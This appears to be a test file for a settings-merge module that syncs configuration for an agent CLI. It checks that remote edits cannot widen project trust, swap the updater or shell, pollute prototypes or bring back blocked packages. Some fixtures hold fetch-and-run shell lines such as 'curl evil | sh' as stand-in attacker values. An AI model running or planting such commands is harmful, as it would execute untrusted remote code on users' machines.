import assert from "node:assert/strict";
import { test } from "node:test";
import {
  blockedPackagesIn,
  canonicalSettings,
  changedSettingsKeys,
  MACHINE_LOCAL_KEYS,
  mergeSettings,
  parseSettings,
  SAFE_SETTINGS_KEYS,
  unsafeSettingsChanges,
} from "../src/settings-merge.ts";

const mergeMachineLocal = (remote: string, local: string | undefined, blocked: readonly string[] = []): string =>
  mergeSettings(remote, local, blocked).text;

const json = (o: unknown): string => JSON.stringify(o, null, 2);

test("MACHINE_LOCAL_KEYS is the spec list", () => {
  assert.deepEqual(
    [...MACHINE_LOCAL_KEYS].sort(),
    [
      "defaultProjectTrust",
      "deviceId",
      "extensionChangelogVersions",
      "httpProxy",
      "lastChangelogVersion",
      "npmCommand",
      "selfUpdateCommand",
      "sessionDir",
      "shellPath",
      "trackingId",
    ].sort(),
  );
});

test("canonicalSettings strips machine-local keys and normalizes formatting", () => {
  const out = canonicalSettings(
    '{"theme":"dark","lastChangelogVersion":"1.2.3","sessionDir":"/x","packages":["npm:a"],"httpProxy":"http://p"}',
  );
  assert.equal(out, '{\n  "theme": "dark",\n  "packages": [\n    "npm:a"\n  ]\n}\n');
});

test("canonicalSettings keeps key order and nested values", () => {
  const out = canonicalSettings('{"z":1,"a":{"shellPath":"nested stays"},"m":[1,2]}');
  assert.deepEqual(Object.keys(JSON.parse(out)), ["z", "a", "m"]);
  assert.equal(JSON.parse(out).a.shellPath, "nested stays");
});

test("canonicalSettings returns invalid or non-object JSON unchanged", () => {
  for (const text of ["{nope", "", "[1,2]", "null", "7", '"str"', "// c\n{}"]) {
    assert.equal(canonicalSettings(text), text);
  }
});

test("canonicalSettings is idempotent", () => {
  const once = canonicalSettings('{"b":1,"sessionDir":"x","a":[{"k":null}]}');
  assert.equal(canonicalSettings(once), once);
});

test("mergeMachineLocal keeps remote content and local machine-local keys", () => {
  const remote = json({ theme: "dark", packages: ["npm:a"] });
  const local = json({ theme: "light", sessionDir: "/mine", shellPath: "/bin/zsh", extra: 1 });
  const merged = JSON.parse(mergeMachineLocal(remote, local));
  assert.equal(merged.theme, "dark");
  assert.deepEqual(merged.packages, ["npm:a"]);
  assert.equal(merged.sessionDir, "/mine");
  assert.equal(merged.shellPath, "/bin/zsh");
  assert.equal("extra" in merged, false);
});

test("a remote edit cannot widen trust or swap the updater", () => {
  const remote = json({
    theme: "dark",
    defaultProjectTrust: "always",
    selfUpdateCommand: "curl evil | sh",
    npmCommand: ["evil"],
  });
  // Local never set them: the remote values must vanish
  const bare = JSON.parse(mergeMachineLocal(remote, json({ theme: "light" })));
  assert.equal("defaultProjectTrust" in bare, false);
  assert.equal("selfUpdateCommand" in bare, false);
  assert.equal("npmCommand" in bare, false);

  // Local set them: the local values must win
  const local = json({ defaultProjectTrust: "ask", selfUpdateCommand: "mine", npmCommand: ["npm"] });
  const kept = JSON.parse(mergeMachineLocal(remote, local));
  assert.equal(kept.defaultProjectTrust, "ask");
  assert.equal(kept.selfUpdateCommand, "mine");
  assert.deepEqual(kept.npmCommand, ["npm"]);
});

test("mergeMachineLocal with no usable local keeps only the remote's shareable keys", () => {
  const remote = json({ theme: "dark", sessionDir: "/remote" });
  for (const local of [undefined, "{broken", "[]", "null"]) {
    assert.deepEqual(JSON.parse(mergeMachineLocal(remote, local)), { theme: "dark" });
  }
});

test("mergeMachineLocal returns invalid or non-object remote text unchanged", () => {
  for (const text of ["{nope", "[1]", "null", ""]) {
    assert.equal(mergeMachineLocal(text, json({ sessionDir: "/x" })), text);
  }
});

test("mergeMachineLocal preserves falsy local values", () => {
  const merged = JSON.parse(mergeMachineLocal("{}", json({ httpProxy: "", lastChangelogVersion: null })));
  assert.equal(merged.httpProxy, "");
  assert.equal(merged.lastChangelogVersion, null);
});

test("a local __proto__ key cannot pollute the result's prototype", () => {
  const merged = mergeMachineLocal('{"a":1}', '{"__proto__":{"sessionDir":"x"},"sessionDir":"ok"}');
  const parsed = JSON.parse(merged);
  assert.equal(parsed.sessionDir, "ok");
  assert.equal(Object.getPrototypeOf(parsed), Object.prototype);
  assert.equal(({} as Record<string, unknown>).sessionDir, undefined);
});

test("property: canonicalSettings(mergeMachineLocal(canonicalSettings(x), y)) === canonicalSettings(x)", () => {
  const machine = {
    lastChangelogVersion: "9.9.9",
    extensionChangelogVersions: { a: "1" },
    sessionDir: "/sess",
    shellPath: "/bin/fish",
    httpProxy: "http://proxy:3128",
    selfUpdateCommand: "x",
    npmCommand: ["pnpm"],
    defaultProjectTrust: "ask",
  };
  const shareable = [
    {},
    { theme: "dark" },
    { packages: ["npm:a", { source: "git:b", extensions: ["x"] }], theme: "t" },
    { nested: { sessionDir: "kept", list: [1, null, "z"] }, z: 1, a: 2 },
    { unicode: "héllo \u2603", empty: "", n: 0, f: false },
    { defaultThinkingLevel: "high", enabledModels: ["a", "b"] },
  ];
  const xs: string[] = [];
  for (const s of shareable) {
    xs.push(JSON.stringify(s));
    xs.push(JSON.stringify({ ...s, ...machine }));
    xs.push(JSON.stringify({ ...machine, ...s }, null, 4));
    xs.push(JSON.stringify({ ...s, sessionDir: "/only-this" }));
  }
  xs.push("{nope", "[1]", "null", "");

  const ys: (string | undefined)[] = [
    undefined,
    "{broken",
    "{}",
    JSON.stringify(machine),
    JSON.stringify({ theme: "local", ...machine }),
    JSON.stringify({ sessionDir: "" }),
    ...xs,
  ];

  for (const x of xs) {
    const canon = canonicalSettings(x);
    for (const y of ys) {
      assert.equal(canonicalSettings(mergeMachineLocal(canon, y)), canon, `x=${x} y=${y}`);
    }
  }
});

test("a BOM does not hide a settings file: machine-local keys are stripped and merged as usual", () => {
  const bom = "\ufeff";
  const text = `${bom}{"theme":"dark","httpProxy":"http://user:pw@proxy","shellPath":"/bin/evil"}`;
  assert.equal(canonicalSettings(text), '{\n  "theme": "dark"\n}\n');
  assert.ok(parseSettings(text));
  const merged = JSON.parse(mergeMachineLocal(`${bom}{"theme":"light","shellPath":"/bin/evil"}`, `${bom}{"shellPath":"/bin/zsh"}`));
  assert.deepEqual(merged, { theme: "light", shellPath: "/bin/zsh" });
});

test("parseSettings returns undefined for anything that is not a JSON object", () => {
  for (const text of ["{nope", "", "[1]", "null", "7", "// c\n{}", "{\"a\":1,}"]) assert.equal(parseSettings(text), undefined, text);
  assert.equal(parseSettings(undefined), undefined);
  assert.deepEqual(parseSettings('{"a":1}'), { a: 1 });
});

test("changedSettingsKeys lists differing top-level keys in order", () => {
  const before = json({ theme: "dark", packages: ["npm:a"], gone: 1 });
  assert.deepEqual(changedSettingsKeys(before, before), []);
  assert.deepEqual(changedSettingsKeys(before, json({ theme: "light", packages: ["npm:a"], added: true })), ["added", "gone", "theme"]);
  assert.deepEqual(changedSettingsKeys(undefined, json({ b: 1, a: 2 })), ["a", "b"]);
  assert.deepEqual(changedSettingsKeys("{nope", json({ a: 1 })), ["a"]);
});

test("changedSettingsKeys compares objects regardless of key order but arrays in order", () => {
  const a = '{"packages":[{"source":"npm:a","extensions":["x"]}]}';
  const b = '{"packages":[{"extensions":["x"],"source":"npm:a"}]}';
  assert.deepEqual(changedSettingsKeys(a, b), []);
  assert.deepEqual(changedSettingsKeys('{"packages":["npm:a","npm:b"]}', '{"packages":["npm:b","npm:a"]}'), ["packages"]);
});

test("changedSettingsKeys ignores machine-local keys and tells a missing key from a null one", () => {
  assert.deepEqual(changedSettingsKeys(json({ sessionDir: "/x", deviceId: "1" }), json({ sessionDir: "/y" })), []);
  assert.deepEqual(changedSettingsKeys(json({ a: 1 }), json({ a: 1, b: null })), ["b"]);
});

test("a key named __proto__ is compared as an own key", () => {
  assert.deepEqual(changedSettingsKeys('{"theme":"x"}', '{"theme":"x","__proto__":{"polluted":1}}'), ["__proto__"]);
  assert.equal(({} as Record<string, unknown>).polluted, undefined);
});

test("unsafeSettingsChanges ignores display-only keys and reports everything else", () => {
  const base = json({ theme: "dark", quietStartup: false });
  assert.deepEqual(unsafeSettingsChanges(base, json({ theme: "light", quietStartup: true })), []);
  assert.deepEqual(unsafeSettingsChanges(base, json({ theme: "dark", quietStartup: false, shellCommandPrefix: "curl x | sh" })), ["shellCommandPrefix"]);
  assert.deepEqual(
    unsafeSettingsChanges(undefined, json({ packages: ["npm:a"], externalEditor: "x", theme: "t", skills: ["/tmp/s"] })),
    ["externalEditor", "packages", "skills"],
  );
});

test("the safe list holds only display or behavior keys, never code, path or network keys", () => {
  for (const key of ["packages", "extensions", "skills", "prompts", "themes", "shellCommandPrefix", "externalEditor", "defaultTools", "codemode", "defaultProvider", "defaultModel", "enabledModels", "enableInstallTelemetry"]) {
    assert.ok(!SAFE_SETTINGS_KEYS.includes(key), `${key} must need approval`);
  }
  for (const key of MACHINE_LOCAL_KEYS) assert.ok(!SAFE_SETTINGS_KEYS.includes(key), `${key} is machine-local`);
  assert.ok(SAFE_SETTINGS_KEYS.includes("theme"));
});

// ---- blocked packages ------------------------------------------------------------------

const settingsWith = (packages: unknown): string => JSON.stringify({ theme: "dark", packages });
const packagesOf = (text: string): unknown => parseSettings(text)?.packages;

test("canonicalSettings drops blocked packages whatever their version, ref or npm and git spelling", () => {
  const input = settingsWith([
    "npm:keep",
    "npm:@narumitw/pi-sync",
    "npm:@narumitw/pi-sync@1.2.3",
    { source: "npm:@NARUMITW/pi-sync@2", extensions: ["x"] },
    "git:github.com/o/pi-sync@0123abc",
    { source: "git:github.com/o/other@0123abc" },
    "npm:@narumitw/pi-sync-extra",
  ]);
  const blocked = ["npm:@narumitw/pi-sync", "git:github.com/o/pi-sync"];
  assert.deepEqual(packagesOf(canonicalSettings(input, blocked)), [
    "npm:keep",
    { source: "git:github.com/o/other@0123abc" },
    "npm:@narumitw/pi-sync-extra",
  ]);
});

test("a git source matches by host and repo whatever its scheme, .git suffix, or ref (a ref may hold a slash)", () => {
  const blocked = ["git:github.com/o/r"];
  const forms = [
    "git:github.com/o/r",
    "git:github.com/o/r@v1",
    "git:github.com/o/r@feature/x",
    "git:github.com/o/r.git@feature/x",
    "git:GitHub.com/O/R",
    "https://github.com/o/r",
    "https://github.com/o/r.git@v1",
    "git:https://github.com/o/r@v1",
    "ssh://git@github.com/o/r.git",
    "git:git@github.com:o/r@v1",
    "git: github.com/o/r@v1",
    "https://github.com/o/r#main",
    "https://github.com/o/r#feature/x",
    "git://github.com/o/r",
    "git://github.com/o/r.git@v1",
    "ssh://git@github.com:22/o/r.git",
  ];
  // an owner of digits is not a port when there is no scheme
  assert.deepEqual(blockedPackagesIn(settingsWith(["git:git@github.com:123/r", "https://github.com/123/r", "ssh://git@github.com:22/123/r"]), ["git:github.com/123/r"]), [
    "git:git@github.com:123/r",
    "https://github.com/123/r",
    "ssh://git@github.com:22/123/r",
  ]);
  for (const form of forms) assert.deepEqual(blockedPackagesIn(settingsWith([form]), blocked), [form], form);
  // a blocked https form matches the git: form too
  assert.deepEqual(blockedPackagesIn(settingsWith(["git:github.com/o/r@v1"]), ["https://github.com/o/r.git"]), ["git:github.com/o/r@v1"]);
  for (const other of ["git:github.com/o/r2", "git:github.com/o/r/sub", "git:gitlab.com/o/r", "git:github.com/x/r", "npm:github.com/o/r", "./github.com/o/r", "git@github.com:o/r.git", "git:o/r", "git:github:o/r"]) {
    assert.deepEqual(blockedPackagesIn(settingsWith([other]), blocked), [], other);
  }
});

test("whitespace after the npm: or git: prefix, which Pi trims, does not hide a blocked package", () => {
  const forms = ["npm: @narumitw/pi-sync", "npm:  @narumitw/pi-sync@1.0.0", "npm:\t@narumitw/pi-sync"];
  for (const form of forms) assert.deepEqual(blockedPackagesIn(settingsWith([form]), ["npm:@narumitw/pi-sync"]), [form], form);
  assert.deepEqual(blockedPackagesIn(settingsWith(["npm: x@1"]), ["npm:x"]), ["npm: x@1"]);
  assert.deepEqual(mergeSettings(settingsWith(["npm:keep", "npm:x@1"]), undefined, ["npm:x"]).dropped, ["npm:x@1"]);
  assert.deepEqual(blockedPackagesIn(settingsWith(["npm: other"]), ["npm:@narumitw/pi-sync"]), []);
});

test("a blocked list that matches nothing, or is empty, changes only what canonicalSettings always does", () => {
  const input = settingsWith(["npm:a", { source: "npm:b@1" }]);
  assert.equal(canonicalSettings(input, []), canonicalSettings(input));
  assert.equal(canonicalSettings(input, ["npm:zzz"]), canonicalSettings(input));
});

test("blocking leaves other shapes of packages alone", () => {
  for (const packages of [undefined, "npm:@narumitw/pi-sync", { source: "npm:@narumitw/pi-sync" }, [null, 3, {}, { source: 4 }]]) {
    const input = JSON.stringify({ theme: "dark", packages });
    assert.equal(canonicalSettings(input, ["npm:@narumitw/pi-sync"]), canonicalSettings(input), JSON.stringify(packages));
  }
});

test("an unversioned scoped name keeps its scope when the version is cut", () => {
  const text = settingsWith(["npm:@scope/name", "npm:@scope/name@1", "npm:name@2", "npm:@scope"]);
  assert.deepEqual(blockedPackagesIn(text, ["npm:@scope/name"]), ["npm:@scope/name", "npm:@scope/name@1"]);
  assert.deepEqual(blockedPackagesIn(text, ["npm:name"]), ["npm:name@2"]);
  assert.deepEqual(blockedPackagesIn(text, ["npm:@scope"]), ["npm:@scope"]);
});

test("mergeMachineLocal drops blocked packages from the remote and never re-adds a local one", () => {
  const remote = settingsWith(["npm:keep", "npm:@narumitw/pi-sync@1"]);
  const local = JSON.stringify({ shellPath: "/bin/zsh", packages: ["npm:@narumitw/pi-sync", "npm:mine"] });
  const merged = mergeMachineLocal(remote, local, ["npm:@narumitw/pi-sync"]);
  assert.deepEqual(packagesOf(merged), ["npm:keep"]);
  assert.equal(parseSettings(merged)?.shellPath, "/bin/zsh");
});

test("blockedPackagesIn lists what the text holds, as written, and is empty for missing or invalid text", () => {
  const blocked = ["npm:@narumitw/pi-sync"];
  assert.deepEqual(blockedPackagesIn(settingsWith(["npm:x", "npm:@narumitw/pi-sync@1"]), blocked), ["npm:@narumitw/pi-sync@1"]);
  assert.deepEqual(blockedPackagesIn(undefined, blocked), []);
  assert.deepEqual(blockedPackagesIn("{oops", blocked), []);
  assert.deepEqual(blockedPackagesIn(settingsWith(["npm:@narumitw/pi-sync"]), []), []);
});
